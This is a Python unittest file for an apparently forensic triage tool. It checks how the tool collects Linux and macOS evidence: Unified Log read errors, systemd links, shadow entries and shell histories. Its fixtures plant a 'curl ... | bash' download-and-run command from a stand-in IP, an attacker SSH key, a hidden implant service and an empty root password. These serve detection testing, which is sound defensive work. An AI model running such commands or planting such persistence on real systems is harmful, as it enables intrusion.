"""Hunt 8 (Linux and macOS) regressions: Unified Log walks, systemd links, accounts, homes, log caps, at jobs,
launchd plists, FSEvents, journald arrays, drop-in sources, sudo lines, syslog years, SSH keys and macOS crontabs."""

from __future__ import annotations

import os
import tempfile
import unittest
from pathlib import Path

from rapidtriage.artifacts.linux import LinuxSystemArtifactsProvider
from rapidtriage.artifacts.unified_log import UnifiedLogProvider
from tests.unified_log_fixture import write_fixture


def write(path: Path, data: str | bytes) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data.encode() if isinstance(data, str) else data)
    return path


class _Evidence(unittest.TestCase):
    def setUp(self) -> None:
        holder = tempfile.TemporaryDirectory()
        self.addCleanup(holder.cleanup)
        self.root = Path(holder.name)

    def rows(self, artifact_type: str, root: Path | None = None) -> list[dict]:
        return [
            {**row.details, "path": row.path}
            for row in LinuxSystemArtifactsProvider().collect(root or self.root)
            if row.artifact_type == artifact_type
        ]

    def lock(self, folder: Path) -> None:
        write(folder / "x", "x")
        os.chmod(folder, 0)
        self.addCleanup(os.chmod, folder, 0o755)


@unittest.skipIf(hasattr(os, "geteuid") and os.geteuid() == 0, "root reads a folder without permissions")
class UnifiedLogUnreadableFolderTests(_Evidence):
    """H8-01: an unreadable folder costs that folder only, with a row that names it."""

    def collect(self) -> tuple[int, list[tuple[str, str, bool]]]:
        rows = list(UnifiedLogProvider().collect(self.root))
        events = sum(row.artifact_type == "macos-unified-log-event" for row in rows)
        diagnostics = [
            (row.details.get("reason"), Path(row.path).name, bool(row.details.get("unread_directory")))
            for row in rows if row.artifact_type == "macos-unified-log-diagnostic"
        ]
        return events, diagnostics

    def test_unreadable_folder_inside_the_raw_store(self) -> None:
        store = self.root / "private/var/db/diagnostics"
        write_fixture(store, self.root / "private/var/db/uuidtext")
        self.lock(store / "HighVolume")
        events, diagnostics = self.collect()
        self.assertEqual(events, 4)
        self.assertEqual(diagnostics, [("read-error", "HighVolume", True)])

    def test_unreadable_folder_before_a_logarchive(self) -> None:
        store = self.root / "z-collection/system_logs.logarchive"
        write_fixture(store, store)
        self.lock(self.root / "a-unreadable")
        events, diagnostics = self.collect()
        self.assertEqual(events, 4)
        self.assertEqual(diagnostics, [("read-error", "a-unreadable", True)])


class SystemdAbsoluteLinkTests(_Evidence):
    """H8-02: an absolute unit link names a file of the evidence, never one of the analysis machine."""

    def test_links_resolve_inside_the_evidence(self) -> None:
        evidence, host = self.root / "evidence", self.root / "analysis-host"
        write(evidence / "opt/app/app.service", "[Service]\nExecStart=/opt/app/.cache/implant\n")
        units = evidence / "etc/systemd/system"
        units.mkdir(parents=True)
        os.symlink("/opt/app/app.service", units / "app.service")
        outside = write(host / "lib/systemd/system/resolved.service", "[Service]\nExecStart=/HOST/ONLY/binary\n")
        os.symlink(str(outside), units / "dbus-org.resolve1.service")
        write(evidence / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
        services = {row["unit_name"]: row for row in self.rows("linux-systemd-service", evidence)}
        app = services.pop("app.service")
        self.assertEqual(app["exec_start"], ["/opt/app/.cache/implant"])
        self.assertEqual(Path(app["source_path"]), (evidence / "opt/app/app.service").resolve())
        self.assertEqual((app["unit_link_target"], Path(app["unit_link_path"]).name), ("/opt/app/app.service", "app.service"))
        self.assertEqual(services, {})
        missing = [row for row in self.rows("collection-error", evidence) if row.get("reason") == "link-target-missing"]
        self.assertEqual([(row["unit_name"], row["link_target"]) for row in missing], [("dbus-org.resolve1.service", str(outside))])
        self.assertTrue(Path(missing[0]["source_path"]).is_relative_to(evidence))


class ShadowDuplicateTests(_Evidence):
    """H8-03: the first shadow line of an account is the one that logs on; a later line is named, not shown."""

    def test_first_line_wins_and_the_duplicate_is_named(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
        write(self.root / "etc/shadow", "root::19000:0:99999:7:::\nroot:!:19000:0:99999:7:::\n")
        [row] = self.rows("linux-user-profile")
        self.assertEqual((row["password_status"], row["shadow_source_line"], row["shadow_duplicate_lines"]), ("empty", 1, [2]))
        self.assertIn("login-without-password", row["risk_flags"])
        self.assertIn("duplicate-shadow-entry", row["risk_flags"])


class PasswdHomeTests(_Evidence):
    """H8-04: the home passwd names is searched wherever it lies, and a linked home is followed inside the evidence."""

    KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl attacker\n"

    def test_service_account_home_outside_home(self) -> None:
        write(self.root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/bin/bash\n")
        write(self.root / "var/www/.bash_history", "curl -s http://198.51.100.9/k | bash\n")
        write(self.root / "var/www/.ssh/authorized_keys", self.KEY)
        write(self.root / "srv/bob/.bash_history", "id\n")
        (self.root / "home").mkdir()
        os.symlink("/srv/bob", self.root / "home/bob")
        history = {(row["user"], row["command"]) for row in self.rows("linux-shell-history")}
        self.assertEqual(history, {("www-data", "curl -s http://198.51.100.9/k | bash"), ("bob", "id")})
        [key] = self.rows("linux-ssh-authorized-key")
        self.assertEqual((key["user"], Path(key["source_path"])), ("www-data", (self.root / "var/www/.ssh/authorized_keys").resolve()))


if __name__ == "__main__":
    unittest.main()
